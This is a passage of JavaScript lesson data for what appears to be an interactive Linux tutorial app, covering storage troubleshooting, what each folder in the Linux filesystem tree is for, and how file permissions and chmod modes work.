   {label:'Disk layers',tag:'EXPERT',title:'From disk to filesystem',text:'A disk gets a partition table (GPT), then partitions. Optionally you add LUKS for encryption and LVM for flexible volumes. Finally you format with a filesystem such as ext4 (can shrink), xfs (grows online, cannot shrink) or btrfs (snapshots and checksums) and mount it. lsblk -f shows the whole stack.',idea:'LVM lets you grow a full volume online with lvextend -r.',scene:{k:6}},
   {label:'Troubleshoot',tag:'EXPERT',title:'When storage goes wrong',text:'No space left on device has three common causes: the disk is full (df -h), the inodes are full (df -i), or a deleted file is still held open (lsof +L1). Find big folders with du, rotate logs, and restart the process holding deleted files. A read-only root after I/O errors means check dmesg, back up, then run fsck from rescue mode.',idea:'Always check dmesg and smartctl before blaming the application.',scene:{k:7}}
  ]
});

/* ---------- Linux folders explained ---------- */
var FHSM=[[["Group", "Root and boot"], ["Survives reboot", "Yes"], ["Who writes", "Installer, updates"], ["Back up?", "Config only"]], [["Group", "Programs"], ["Survives reboot", "Yes"], ["Who writes", "Package manager"], ["Back up?", "No, reinstall"]], [["Group", "Configuration"], ["Survives reboot", "Yes"], ["Who writes", "Admin, packages"], ["Back up?", "Yes, always"]], [["Group", "Changing data"], ["Survives reboot", "Yes"], ["Who writes", "Services, system"], ["Back up?", "Data yes, cache no"]], [["Group", "People and mounts"], ["Survives reboot", "Yes"], ["Who writes", "Users, admin"], ["Back up?", "Yes, /home and /srv"]], [["Group", "Devices"], ["Survives reboot", "Recreated at boot"], ["Who writes", "Kernel and udev"], ["Back up?", "No"]], [["Group", "Virtual"], ["Survives reboot", "No, rebuilt"], ["Who writes", "Kernel"], ["Back up?", "Never"]], [["Group", "Temporary"], ["Survives reboot", "/tmp no, /var/tmp yes"], ["Who writes", "Everyone"], ["Back up?", "No"]], [["Group", "Troubleshooting"], ["Start with", "Logs"], ["Then", "Config"], ["Then", "Live state"]]];
var FHSN=[[["/", "top of the tree", "folder", "run"], ["/boot", "kernel + boot loader", "disk", "ok"], ["/lost+found", "repair leftovers", "shield", "ok"]], [["/bin", "essential commands", "gear", "run"], ["/sbin", "admin commands", "gear", "ok"], ["/usr", "most software", "folder", "ok"], ["/lib", "shared libraries", "file", "ok"], ["/opt", "add-on software", "container", "ok"], ["/usr/local", "your own installs", "user", "ok"]], [["/etc", "system config", "gear", "run"], ["passwd, shadow", "accounts, hashes", "user", "ok"], ["fstab", "mounts at boot", "disk", "ok"], ["ssh/", "SSH server config", "key", "ok"], ["systemd/", "service units", "gear", "ok"], ["nginx/", "web server config", "server", "ok"]], [["/var/log", "all the logs", "file", "run"], ["/var/lib", "app state, databases", "disk", "ok"], ["/var/cache", "rebuildable cache", "folder", "ok"], ["/var/spool", "queues: mail, print, cron", "file", "ok"], ["/var/www", "web site files", "server", "ok"], ["/var/tmp", "temp that survives reboot", "folder", "ok"]], [["/home", "one folder per user", "user", "run"], ["/root", "admin home", "shield", "ok"], ["~/.ssh", "keys and trust", "key", "ok"], ["/srv", "served data", "server", "ok"], ["/mnt", "manual mounts", "disk", "ok"], ["/media", "USB and CD", "disk", "ok"]], [["/dev/sda", "first SATA disk", "disk", "run"], ["/dev/nvme0n1", "NVMe SSD", "disk", "ok"], ["/dev/null", "discards all data", "folder", "ok"], ["/dev/zero", "endless zero bytes", "file", "ok"], ["/dev/urandom", "random bytes", "key", "ok"], ["/dev/pts", "terminal sessions", "gear", "ok"]], [["/proc", "processes and kernel", "gear", "run"], ["/proc/<PID>", "one process", "file", "ok"], ["/proc/sys", "tunable settings", "key", "ok"], ["/sys", "devices and drivers", "server", "ok"], ["/run", "this boot only", "folder", "ok"], ["/run/user", "per-user runtime", "user", "ok"]], [["/tmp", "cleared at reboot", "folder", "run"], ["/var/tmp", "kept across reboots", "folder", "ok"], ["/dev/shm", "in RAM", "disk", "ok"]], [["/var/log", "what happened", "file", "run"], ["/etc", "how it is set up", "gear", "ok"], ["/proc", "what runs now", "server", "ok"], ["/boot", "why it will not boot", "disk", "ok"], ["/home", "user files", "user", "ok"], ["/tmp", "suspicious drops", "folder", "ok"]]];
var FHSC=["Root, boot and recovery", "Programs and libraries", "Config lives in /etc", "/var grows. Watch it.", "Where people and extra disks live", "Devices are files in /dev", "Virtual folders built by the kernel", "Scratch space. Check it for strangers.", "Know where to look first"];
function fhsMetrics(s){return FHSM[s.k].map(function(r){return [r[0],r[1],'ok']})}
function drawFhs(s){
  IOY=70;var o='',q=Qnew(),k=s.k,N=FHSN[k],xs=[0.4,4.9,9.4],n=N.length,ys=n<=3?[2.6]:[0.2,5.2];
  N.forEach(function(d,i){var r=n<=3?0:(i<3?0:1),c=i%3,x=n<=3?xs[i]:xs[c],y=ys[r];o+=fnode(q,x,y,d[0],d[3],d[2],d[1])});
  o+=chip(330,30,FHSC[k],null);
  return Qflush(q)+o;
}
LESSONS.push({
  id:'fhs',icon:'folder',parts:[["folder",{},"Folder","Each top-level folder has one job. Learn the job and you know where to look."],["file",{"t":"doc"},"Config and logs","Settings live in /etc. Evidence of what happened lives in /var/log."],["gear",{},"Virtual folders","/proc, /sys and /dev are generated by the kernel and are not on disk."],["lock",{},"Importance","Some folders are backed up, some are rebuilt, and some are never touched."]],name:'Linux folders explained',
  blurb:'Every important folder in the Linux tree: what it does, what files it holds, and why it matters. Built for reference, from / and /etc to /proc, /var and /tmp.',
  legend:[['c-req','current folder'],['c-res','related'],['c-bad','risky']],
  draw:drawFhs,metrics:fhsMetrics,
  steps:[{"label": "Root and boot", "tag": "START", "title": "/ (root), /boot and /lost+found", "text": "Everything begins at / , the root of the tree. Next to it sit the folders the machine needs to start: /boot holds the kernel and boot loader, and /lost+found catches fragments after a disk repair. Do not confuse / (the root of the tree) with /root (the administrator's home folder).", "idea": "If /boot is full or damaged, the server may not start at all.", "scene": {"k": 0}, "rows": [["/", "The top of the whole tree. Every other path starts here. Also the name of the root filesystem.", "Only folders: bin, etc, home, var, usr and the rest.", "Everything hangs off it. A full / can stop logins, logs and updates."], ["/boot", "Holds what the machine needs to start before the full system is up.", "vmlinuz-* (kernel), initrd.img-* or initramfs (early boot image), grub/ (boot loader menu and config), System.map, config-*.", "Kernel updates land here. A full /boot breaks apt and dnf upgrades. Damage here means no boot."], ["/lost+found", "Filesystem repair drops orphaned data here after fsck. It exists on ext4 volumes.", "Numbered fragments of files whose names were lost.", "Normally empty. Files here are a sign of a past crash or disk problem."], ["/boot/efi", "The EFI System Partition on UEFI machines.", "EFI/ubuntu, EFI/BOOT, shim and grub .efi files.", "Wrong here and the firmware cannot find the boot loader."]]}, {"label": "Programs", "tag": "PROGRAMS", "title": "/bin, /sbin, /usr, /lib and /opt: where software lives", "text": "Programs and their libraries live in a few well-known places. On modern distributions /bin, /sbin and /lib are symlinks into /usr, so everything installed by the package manager ends up under /usr. Software you add yourself goes in /usr/local or /opt so updates never overwrite it.", "idea": "The package manager owns /usr. You own /usr/local and /opt.", "scene": {"k": 1}, "rows": [["/bin", "Commands every user needs, even in recovery mode.", "ls, cp, mv, cat, bash, grep, chmod, mount.", "Without it nothing works. Usually a symlink to /usr/bin."], ["/sbin", "Commands for system administration, normally run as root.", "fdisk, fsck, ip, iptables, reboot, mkfs, useradd.", "Where disk, network and boot tools live. Usually a symlink to /usr/sbin."], ["/usr", "The largest folder. Read-only shared software and data, owned by the package manager.", "/usr/bin (most programs), /usr/sbin, /usr/lib, /usr/share (docs, icons, man pages), /usr/include (headers), /usr/src.", "Think \"Unix System Resources\", not \"user\". It can usually be rebuilt by reinstalling packages."], ["/usr/local", "Software you install by hand, separate from the package manager.", "/usr/local/bin, /usr/local/sbin, /usr/local/lib, /usr/local/etc.", "Updates never touch it, so your custom scripts survive. Put them here."], ["/lib, /lib64", "Shared libraries the programs in /bin and /sbin need, and kernel modules.", "libc.so.6, ld-linux, /lib/modules/<kernel version>/ (drivers).", "A missing library gives \"cannot open shared object file\". Never delete from here."], ["/opt", "Self-contained third-party applications.", "/opt/google/chrome, /opt/splunk, /opt/aws-cli, vendor tools that ship their own libraries.", "A clean place for big vendor software that does not follow the normal layout."]]}, {"label": "Configuration", "tag": "CONFIG", "title": "/etc: the control room", "text": "/etc holds configuration for the whole system. Almost all of it is plain text you can read and edit. Most fixes in this section start with the question \"which file in /etc controls this?\". Always copy a file before you change it, and test the syntax before reloading a service.", "idea": "Back up /etc. Rebuilding a server is easy if the config is saved.", "scene": {"k": 2}, "rows": [["/etc/passwd", "List of accounts: name, UID, GID, home folder and shell. Readable by everyone.", "alice:x:1001:1001::/home/alice:/bin/bash", "Check for unknown accounts or UID 0 entries during an investigation. Password hashes are not here."], ["/etc/shadow", "Password hashes and ageing rules. Only root can read it.", "alice:$y$j9T$...:19800:0:99999:7:::", "If a copy leaks, passwords can be cracked offline. Mode must be 640 or 600."], ["/etc/group, /etc/sudoers", "Group memberships, and who may use sudo. Edit sudoers only with visudo.", "sudo:x:27:alice  and  %admin ALL=(ALL) ALL", "Controls privilege. Review it in every audit."], ["/etc/fstab", "What gets mounted at boot, and with which options.", "UUID=... /data ext4 defaults,nofail 0 2", "A bad line can stop the boot. Test with mount -a."], ["/etc/hosts, hostname, resolv.conf", "Local name lookups, this machine's name and which DNS servers to ask.", "127.0.0.1 localhost, nameserver 1.1.1.1", "First place to look when names do not resolve."], ["/etc/ssh/", "Settings for the SSH server and client. sshd_config is the key file.", "sshd_config, ssh_config, ssh_host_*_key", "PermitRootLogin and PasswordAuthentication here decide how safe remote login is."], ["/etc/systemd/ and /etc/cron.*", "Your own service overrides, and scheduled job folders.", "system/*.service, cron.d/, cron.daily/, crontab", "Persistence spots. Attackers add jobs here, so audit them."], ["/etc/apt/ or /etc/yum.repos.d/", "Where the package manager looks for software.", "sources.list, sources.list.d/, *.repo files", "Wrong or untrusted repositories are a supply-chain risk."], ["/etc/nginx/, /etc/apache2/, /etc/mysql/", "Per-application configuration folders.", "nginx.conf, sites-enabled/, mysqld.cnf", "Each service keeps its settings in its own folder under /etc."], ["/etc/os-release, /etc/environment, /etc/profile", "Which distribution this is, and system-wide variables and login settings.", "NAME=\"Ubuntu\", PATH=...", "Quick way to confirm the OS version, and where a global PATH is set."]]}, {"label": "Changing data", "tag": "VAR", "title": "/var: logs, databases, caches and queues", "text": "/var holds data that changes while the system runs. It is where servers fill up, and where you go first when something breaks. Logs, databases, mail queues, caches and web content all live here, so give /var its own disk on busy servers.", "idea": "When a server stops with \"No space left on device\", check /var first.", "scene": {"k": 3}, "rows": [["/var/log", "Log files for the system and most services.", "syslog or messages, auth.log or secure, kern.log, dpkg.log, nginx/access.log and error.log, journal/, wtmp, btmp, lastlog.", "Your main troubleshooting and security evidence. Never wipe it before copying it."], ["/var/lib", "Persistent state that programs keep between runs.", "mysql/, postgresql/, docker/ (images, volumes), dpkg/ and rpm/ (package database), systemd/, apt/.", "Contains your databases and container data. Back it up. Docker alone can fill it."], ["/var/cache", "Data programs can recreate, kept to speed things up.", "apt/archives (downloaded .deb files), man/, fontconfig/.", "Safe to clear (sudo apt clean) when you need space."], ["/var/spool", "Queues of work waiting to be processed.", "mail/, cron/crontabs/ (user crontabs), cups/ (print jobs), at/.", "Stuck mail or print jobs sit here. Also where user crontabs are stored."], ["/var/www, /srv", "Default folder for websites served by Apache or nginx (/var/www on Debian). /srv is the generic spot.", "html/index.html, uploaded files, app code.", "Public-facing content, so permissions here matter for security."], ["/var/tmp", "Temporary files that must survive a reboot.", "Installer scratch files, long-running job data.", "Unlike /tmp it is not cleared at boot, so it can grow quietly."], ["/var/backups, /var/mail, /var/run", "Small system backups, local mail boxes, and a link to /run.", "dpkg.status.0, passwd.bak, root mailbox.", "Handy for recovering old config copies. /var/run is a symlink to /run."]]}, {"label": "People and mounts", "tag": "USERS", "title": "/home, /root, /srv, /mnt and /media: people and extra storage", "text": "Each ordinary user gets a private folder in /home. The administrator has /root, deliberately separate so it stays available when /home is on another disk. External and network disks are attached under /mnt (by hand) or /media (automatically).", "idea": "Back up /home. It holds the only copy of what people created.", "scene": {"k": 4}, "rows": [["/home", "One private folder per ordinary user, such as /home/athul. Shortcut: ~", "Documents, projects, downloads, and hidden dotfiles: .bashrc, .profile, .bash_history, .config/, .local/, .ssh/.", "Personal data and settings. Mode 700 or 750. A separate disk makes OS reinstalls painless."], ["~/.ssh", "Holds a user's SSH identity and trust.", "authorized_keys (who may log in), id_ed25519 (private key), id_ed25519.pub, known_hosts, config.", "Folder must be 700 and private keys 600 or SSH refuses them. A planted key here gives an attacker silent access."], ["/root", "Home folder of the root user.", "Root's .bashrc, .ssh/, scripts and history.", "Not inside /home, so root can work even if /home fails to mount. Mode 700."], ["/srv", "Data this machine serves to others.", "FTP, web, Git or NFS content under srv/ftp, srv/www.", "Keeps service data apart from system folders and easy to back up."], ["/mnt", "A temporary mount point you use by hand.", "Whatever you mount there, such as mount /dev/sdb1 /mnt.", "Convenient for one-off work like a repair. Empty by default."], ["/media", "Removable media mounted automatically.", "/media/athul/USBSTICK, CD or DVD discs.", "Desktop systems create folders here on plug-in. Servers rarely use it."]]}, {"label": "Devices", "tag": "DEV", "title": "/dev: every device is a file", "text": "In Linux hardware shows up as files. Reading and writing these files talks to the device. Disks are block devices, terminals and random sources are character devices. Some are tiny tools you use daily, like /dev/null, which swallows anything you write to it.", "idea": "Double-check the device name before writing to a disk. /dev/sdb and /dev/sdc are not the same.", "scene": {"k": 5}, "rows": [["/dev/sda, sdb, sda1", "Disks and their partitions. sd = SCSI/SATA/USB disk, then a letter per disk and a number per partition.", "/dev/sda (whole disk), /dev/sda1 (first partition).", "Names can change between boots, so use UUIDs in fstab. Writing to the wrong one destroys data."], ["/dev/nvme0n1, /dev/vda, /dev/xvda", "NVMe SSDs (nvme0n1p1 is a partition), and virtual disks on KVM or Xen / AWS.", "nvme0n1p1, vda1, xvda1.", "Common on modern servers and cloud VMs."], ["/dev/null", "The black hole. Everything written is discarded, reading gives nothing.", "Used as command > /dev/null or 2>/dev/null.", "Silences noisy output in scripts and cron jobs."], ["/dev/zero", "Produces an endless stream of zero bytes.", "dd if=/dev/zero of=test bs=1M count=100 makes a 100 MB file.", "Used to create blank files and test disk speed."], ["/dev/random, /dev/urandom", "Random bytes from the kernel.", "head -c 32 /dev/urandom | base64 makes a secret.", "Source of keys, tokens and salts. Use urandom for almost everything."], ["/dev/tty, /dev/pts/*, /dev/shm", "Your terminal, remote sessions, and a RAM-backed shared folder.", "/dev/pts/0 for your SSH session, who shows these.", "Shows who is logged in. /dev/shm is fast, RAM-only temp space."], ["/dev/mapper/, /dev/disk/by-uuid/", "LVM and encrypted volumes, and stable names for disks.", "vg0-data, by-uuid/3f2c-..., by-label/, by-id/.", "Stable names are safer than sdX for scripts and mounts."]]}, {"label": "Kernel windows", "tag": "KERNEL", "title": "/proc, /sys and /run: the live system as files", "text": "These folders are not on disk. The kernel generates them as you read. /proc describes processes and kernel state, /sys describes devices and drivers, and /run holds runtime data for this boot such as PID files and sockets. They are how tools like ps, free and ip get their answers.", "idea": "Files in /proc show size 0 but have content. They are made when you read them.", "scene": {"k": 6}, "rows": [["/proc", "A live view of processes and the kernel. Lives in memory.", "cpuinfo, meminfo, uptime, loadavg, version, mounts, cmdline, net/, and a numbered folder for every PID.", "free, top, ps and uptime just read these. Handy when tools are missing."], ["/proc/<PID>/", "Everything about one running process.", "cmdline, status, environ, cwd (link to its folder), exe (link to the program), fd/ (open files), maps.", "Key for incident response: ls -l /proc/PID/exe shows what really runs, even if the file was deleted."], ["/proc/sys/", "Kernel settings you can read and change live. sysctl is the friendly front end.", "net/ipv4/ip_forward, vm/swappiness, kernel/hostname.", "Tune networking and memory. Changes vanish at reboot unless stored in /etc/sysctl.d."], ["/sys", "A tidy view of hardware, drivers and kernel objects.", "class/net/eth0/ (interface info), block/sda/ (disk size and queue), devices/, power/.", "Lets you read sensors and tweak devices, such as setting a disk scheduler."], ["/run", "Runtime data for the current boot, kept in RAM (tmpfs).", "PID files (nginx.pid), sockets (docker.sock, systemd/), lock/, user/1000/.", "Cleared at every boot. /var/run is a link to it."]]}, {"label": "Temporary", "tag": "TEMP", "title": "/tmp, /var/tmp and /dev/shm: scratch space", "text": "Temporary folders are writable by everyone, so they are also where attackers drop tools. Anything here may disappear: /tmp is usually cleared at reboot, /var/tmp survives reboots, and /dev/shm lives in RAM. The sticky bit stops users deleting each other's files.", "idea": "Never keep anything important in /tmp. Do review it during an investigation.", "scene": {"k": 7}, "rows": [["/tmp", "Scratch space for every program and user. Mode 1777, so anyone can create files but only owners delete theirs.", "Session files, installer extracts, sockets, scripts, editor swap files.", "Cleaned at boot or by systemd-tmpfiles. Mount with noexec to limit malware."], ["/var/tmp", "Temporary files that need to outlive a reboot.", "Long jobs, package builds, crash dumps.", "Not cleaned at boot, so it can silently fill the disk."], ["/dev/shm", "Shared memory folder backed by RAM.", "Process-to-process data, some browser and database temp files.", "Very fast, but uses RAM. Unexpected executables here are a red flag."]]}, {"label": "Where to look", "tag": "MAP", "title": "Symptom to folder: a troubleshooting map", "text": "Now put the whole tree to work. When something goes wrong, the symptom usually points to one or two folders. Use this map as a starting point, then follow the evidence.", "idea": "Config in /etc, evidence in /var/log, live facts in /proc, data in /var/lib and /home.", "scene": {"k": 8}, "rows": [["Service will not start", "Read its log, then its config.", "journalctl -u name, /var/log/<name>/, /etc/<name>/", "The first error line is usually the real cause."], ["Disk full or \"No space left\"", "Find what grew.", "df -h, then du -xh /var --max-depth=1; check /var/log, /var/lib/docker, /tmp, and df -i for inodes.", "Logs and container data are the usual culprits."], ["Who logged in, failed logins", "Read the authentication log.", "/var/log/auth.log (Debian) or /var/log/secure (RHEL), last, lastb, /var/log/wtmp", "Core SOC evidence for brute force and breaches."], ["Will not boot", "Boot files and mounts.", "/boot, /etc/fstab, dmesg, rescue mode, /boot/grub/grub.cfg", "A bad fstab line or a missing kernel is the classic cause."], ["Wrong DNS or name not found", "Resolver settings.", "/etc/resolv.conf, /etc/hosts, /etc/nsswitch.conf", "Check these before blaming the network."], ["Strange process or connection", "Inspect the live process.", "/proc/PID/exe, /proc/PID/cmdline, ss -tunap, /tmp, /dev/shm", "Look for programs running from temporary folders."], ["Permission denied", "Ownership and mode.", "ls -ld on the path and every parent, id, /etc/group, getfacl", "Every folder in the path needs x for you."], ["Package or update problems", "Package database and repos.", "/etc/apt/, /var/lib/dpkg, /var/log/apt, /var/cache/apt, /boot space", "A full /boot is a very common cause."]]}]
});

/* ---------- Linux permissions lesson ---------- */
var PRMM=[[["Level", "Beginner"], ["Command", "ls -l"], ["Sets", "owner, group, others"], ["Match order", "owner, group, others"]], [["Level", "Beginner"], ["r w x", "4 2 1"], ["Example", "rw- = 6"], ["Result", "644"]], [["Level", "Beginner"], ["Values", "r4 w2 x1"], ["Folder x", "enter and reach"], ["Delete needs", "w on the folder"]], [["Level", "Beginner"], ["Command", "chmod"], ["Safe default", "644 file, 755 dir"], ["Avoid", "777"]], [["Level", "Intermediate"], ["Commands", "chown chgrp id"], ["Group change", "needs re-login"], ["Careful with", "chown -R"]], [["Level", "Intermediate"], ["Command", "umask"], ["Default", "022"], ["Strict", "077"]], [["Level", "Intermediate"], ["First tool", "namei -l"], ["Second", "id"], ["Last", "security logs"]], [["Level", "Advanced"], ["Octal", "4755  2775  1777"], ["Audit", "find -perm -4000"], ["Mount flag", "nosuid"]], [["Level", "Advanced"], ["Show", "getfacl"], ["Set", "setfacl -m"], ["Marker", "+ in ls -l"]], [["Level", "Advanced"], ["Edit with", "visudo"], ["Audit", "sudo -l"], ["Avoid", "NOPASSWD: ALL"]], [["Level", "Expert"], ["SELinux", "getenforce, ls -Z"], ["AppArmor", "aa-status"], ["Container", "run as non-root"]], [["Level", "Practice"], ["Keys", "700 and 600"], ["Team", "2770 + group"], ["Secrets", "600 or 640"]], [["Level", "Expert"], ["Find", "find -perm"], ["Verify", "dpkg --verify"], ["Restore", "setfacl --restore"]]];
var PRMN=[[["owner", "1st rwx set", "user", "run"], ["group", "2nd rwx set", "user", "ok"], ["others", "3rd rwx set", "user", "ok"], ["type", "- d l c b", "file", "ok"], ["size, date", "columns", "disk", "ok"], ["name", "last column", "file", "ok"]], [["type", "1st character", "file", "ok"], ["owner", "rw- = 6", "user", "run"], ["group", "r-- = 4", "user", "ok"], ["others", "r-- = 4", "user", "ok"], ["octal", "644", "key", "ok"], ["symbolic", "u=rw,go=r", "gear", "ok"]], [["r  read (4)", "see content", "file", "run"], ["w  write (2)", "change content", "gear", "ok"], ["x  execute (1)", "run or enter", "key", "ok"], ["on a file", "content access", "file", "ok"], ["on a folder", "name access", "folder", "ok"], ["no deny rule", "absence = no", "shield", "ok"]], [["644", "files", "file", "run"], ["600", "secrets", "key", "ok"], ["755", "programs, folders", "gear", "ok"], ["700", "private folders", "lock", "ok"], ["750 / 640", "team and config", "folder", "ok"], ["777", "never", "shield", "bad"]], [["chown", "change owner", "user", "run"], ["chgrp", "change group", "user", "ok"], ["id", "who am I", "key", "ok"], ["usermod -aG", "add to group", "gear", "ok"], ["newgrp", "switch group", "folder", "ok"], ["UID / GID", "real identity", "file", "ok"]], [["base 666 / 777", "before umask", "file", "run"], ["umask 022", "644 and 755", "folder", "ok"], ["umask 027", "640 and 750", "lock", "ok"], ["umask 077", "600 and 700", "key", "ok"], ["umask 002", "664 and 775", "user", "ok"], ["systemd UMask=", "for services", "gear", "ok"]], [["x on every folder", "the path rule", "folder", "run"], ["who runs it", "the real user", "user", "ok"], ["groups active", "re-login", "key", "ok"], ["mount / flags", "ro, immutable", "disk", "ok"], ["SELinux / AppArmor", "policy denies", "shield", "ok"], ["test it", "as that user", "gear", "ok"]], [["SUID 4000", "run as owner", "key", "bad"], ["SGID file 2000", "run as group", "gear", "ok"], ["SGID folder 2000", "inherit group", "folder", "run"], ["Sticky 1000", "owner deletes only", "lock", "ok"], ["S or T", "bit without x", "file", "ok"], ["nosuid mount", "ignore SUID", "disk", "ok"]], [["getfacl", "show rules", "file", "run"], ["setfacl -m", "add or change", "gear", "ok"], ["default ACL", "inherited", "folder", "ok"], ["mask", "effective rights", "lock", "ok"], ["chattr +i", "immutable", "shield", "ok"], ["chattr +a", "append only", "file", "ok"]], [["sudo", "one command as root", "key", "run"], ["visudo", "safe editing", "file", "ok"], ["/etc/sudoers.d/", "drop-in rules", "folder", "ok"], ["capabilities", "small slices of root", "shield", "ok"], ["nologin accounts", "service users", "user", "ok"], ["auth.log", "audit trail", "file", "ok"]], [["SELinux", "labels and policy", "shield", "run"], ["AppArmor", "profiles per program", "lock", "ok"], ["mount options", "nosuid noexec nodev", "disk", "ok"], ["Docker USER", "run as non-root", "container", "ok"], ["volume owner", "UID must match", "folder", "ok"], ["Kubernetes", "securityContext", "server", "ok"]], [["~/.ssh", "keys", "key", "run"], ["web root", "www-data", "server", "ok"], ["team folder", "SGID + group", "folder", "ok"], ["secrets .env", "600", "lock", "ok"], ["logs", "app and adm", "file", "ok"], ["scripts", "750", "gear", "ok"]], [["world-writable", "-perm -0002", "shield", "bad"], ["SUID and SGID", "-perm -4000", "key", "ok"], ["no owner", "-nouser", "user", "ok"], ["package defaults", "dpkg --verify", "pkg", "ok"], ["restore", "setfacl --restore", "disk", "ok"], ["namei -l", "trace a path", "file", "run"]]];
var PRMC=["-rwxr-x--- = owner rwx, group r-x, others none", "rw-r--r-- = 4+2 | 4 | 4 = 644", "r=4  w=2  x=1  and folders need x to enter", "Octal: add 4 + 2 + 1 per set", "Right owner and group, then the right mode", "666 minus umask for files, 777 minus umask for folders", "Check the path, the user, then the policy", "4 = SUID, 2 = SGID, 1 = sticky, set as a 4th digit", "ACLs add rules for more users and groups", "Least privilege: only what the job needs", "Another layer on top of rwx", "Pick the closest recipe, then adjust", "Find, verify, repair, keep a baseline"];
function permsMetrics(s){return PRMM[s.k].map(function(r){return [r[0],r[1],'ok']})}
function drawPerms(s){
  IOY=70;var o='',q=Qnew(),k=s.k,N=PRMN[k],xs=[0.4,4.9,9.4],n=N.length,ys=n<=3?[2.6]:[0.2,5.2];
  N.forEach(function(d,i){var r=n<=3?0:(i<3?0:1),c=i%3;o+=fnode(q,n<=3?xs[i]:xs[c],ys[r],d[0],d[3],d[2],d[1])});
  o+=chip(330,30,PRMC[k],null);
  return Qflush(q)+o;
}
LESSONS.push({
  id:'perms',icon:'lock',parts:[["user",{},"Owner, group, others","Three circles of people. Linux uses the first one that matches you."],["lock",{},"rwx and modes","Read 4, write 2, execute 1. 640 or rw-r----- means the same thing."],["key",{},"Special bits and ACLs","SUID, SGID, sticky and per-user rules for the cases rwx cannot cover."],["shield",{},"Least privilege","Give each user and service only the access the job needs."]],name:'Linux permissions',
  blurb:'Everything about Linux permissions in thirteen steps: reading ls -l, decoding rw-r--r-- bit by bit, chmod, ownership, umask, special bits, ACLs, sudo, SELinux, containers, ready-made recipes and auditing.',
  legend:[['c-req','current topic'],['c-res','related'],['c-bad','risky']],
  draw:drawPerms,metrics:permsMetrics,
  steps:[{"label": "Read the mode", "tag": "BASICS", "title": "Reading ls -l: type, owner, group, others", "text": "Every file has an owner, a group and a mode such as -rwxr-x---. The first character is the type. The next nine are three sets of rwx for the owner, the group and everyone else. Linux uses the first set that matches you: owner first, then group, then others. root skips these checks.", "idea": "Only the first matching set applies. An owner with --- is denied even if the group has rwx.", "scene": {"k": 0}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Type character", "The first character says what the item is: - file, d directory, l symbolic link, c character device, b block device, s socket, p named pipe.", "-rw-r--r-- is a file. drwxr-xr-x is a directory. lrwxrwxrwx is a link.", "Know what you are touching before you change it."], ["Owner set (characters 2 to 4)", "Permissions for the user who owns the file.", "rwx means the owner can read, write and execute.", "The owner can also change the mode with chmod."], ["Group set (characters 5 to 7)", "Permissions for members of the file's group.", "r-x means group members may read and execute only.", "How teams share files."], ["Others set (characters 8 to 10)", "Permissions for every other user on the system.", "r-- means everyone else may only read.", "The widest circle. Keep it as small as you can."], ["Which set applies?", "You are checked as owner first. If you are not the owner, as group. Otherwise as others. Only that one set counts.", "Owner has --- and group has rwx: the owner is still denied.", "Explains many \"but the group can write\" puzzles."], ["The other columns", "Link count, owner, group, size in bytes, modified date and name.", "1 athul devs 4096 Dec 1 notes.txt", "ls -ld shows a folder itself. ls -n shows numeric IDs."]]}, {"label": "Decode it", "tag": "BASICS", "title": "Decode rw-r--r-- bit by bit", "text": "Split any mode string into one type character and three triplets. In each triplet r is worth 4, w is 2 and x is 1, and a dash is 0. Add them up for one digit per triplet. So rw- is 4+2+0 = 6, r-- is 4, and rw-r--r-- becomes 644. Try your own below, as letters (rw-r--r--) or as numbers (640, 2775).", "idea": "Read in triplets: owner, group, others. Then add 4, 2 and 1 inside each triplet.", "scene": {"k": 1}, "cols": ["Meaning", "Octal", "Who can do what"], "rows": [["-rw-r--r--", "Regular file. Owner reads and writes. Group and others read only.", "644", "Normal documents and web pages. The usual file default."], ["-rw-------", "Owner reads and writes. Nobody else has any access.", "600", "Private keys, .env files and token files."], ["-rw-r-----", "Owner reads and writes, group reads, others nothing.", "640", "Config files shared with one service group."], ["-rw-rw-r--", "Owner and group read and write, others read.", "664", "Shared team files."], ["-r--r--r--", "Everybody can read, nobody can write.", "444", "Read-only data. Even the owner must chmod to change it."], ["-rw-rw-rw-", "Everybody can read and write.", "666", "Dangerous. Anyone can alter the file."], ["-rwxr-xr-x", "Executable. Owner has everything, group and others read and run.", "755", "Programs and scripts that everyone may run."], ["-rwxr-x---", "Executable for owner and group only.", "750", "Team tools and service binaries."], ["drwxr-xr-x", "Directory. Everyone can list and enter it, only the owner can change it.", "755", "The usual default for folders."], ["drwx------", "Directory only the owner can enter.", "700", "~/.ssh and private folders."], ["drwxrwxr-x", "Directory the owner and group can change.", "775", "Shared team folder. Often with SGID."], ["drwxrwxrwt", "Everyone can write, but the t (sticky) stops deleting other people's files.", "1777", "/tmp."], ["-rwsr-xr-x", "SUID: the s in the owner triplet means it runs as the file owner.", "4755", "/usr/bin/passwd. Audit these."], ["drwxrwsr-x", "SGID: the s in the group triplet makes new files inherit the folder group.", "2775", "Team folders."], ["lrwxrwxrwx", "Symbolic link. The 777 is a placeholder, the target's permissions are what count.", "777 (ignored)", "Do not chmod a link expecting it to protect the target."]], "decoder": true}, {"label": "r, w, x", "tag": "BASICS", "title": "What read, write and execute really mean", "text": "The same three letters mean different things on files and on folders. On a folder, x means you may enter it and reach things inside by name. Deleting a file depends on the write permission of the folder it lives in, not of the file itself.", "idea": "To open /srv/app/data.txt you need x on /, /srv and /srv/app, plus r on the file.", "scene": {"k": 2}, "cols": ["On a file", "On a folder", "Remember"], "rows": [["r (read, value 4)", "View the contents: cat, less, copy.", "List the names inside: ls.", "Reading a file also needs x on every folder above it."], ["w (write, value 2)", "Change or empty the contents.", "Create, rename and delete entries inside, if you also have x.", "A read-only file can still be deleted if you can write to its folder."], ["x (execute, value 1)", "Run it as a program or script.", "Enter it with cd and open things inside by name.", "No x on a folder means nothing inside can be opened, even a world-readable file."], ["- (none)", "No access of that kind.", "No access of that kind.", "There is no explicit deny. Missing permission is the default."], ["r-x on a folder", "Not applicable.", "Can list and enter, but not create or delete.", "The standard read-only shared folder (755)."], ["-wx on a folder", "Not applicable.", "Can enter, create and delete, but cannot list names.", "A drop box. Users can add files they cannot browse."], ["Scripts", "Running ./script.sh needs x. Running bash script.sh only needs r.", "Not applicable.", "A missing x is the usual reason a script says Permission denied."]]}, {"label": "chmod", "tag": "BASICS", "title": "chmod: octal numbers and symbols", "text": "Add the values r=4, w=2, x=1 for each set to get a three-digit mode: 640 is owner rw, group r, others none. Symbolic form changes one thing at a time: u+x adds execute for the owner, go-rwx removes everything for group and others, and capital X only adds execute where it already makes sense.", "idea": "Do not chmod 777. Fix ownership or the group instead.", "scene": {"k": 3}, "cols": ["Meaning", "Typical use", "Why it matters"], "rows": 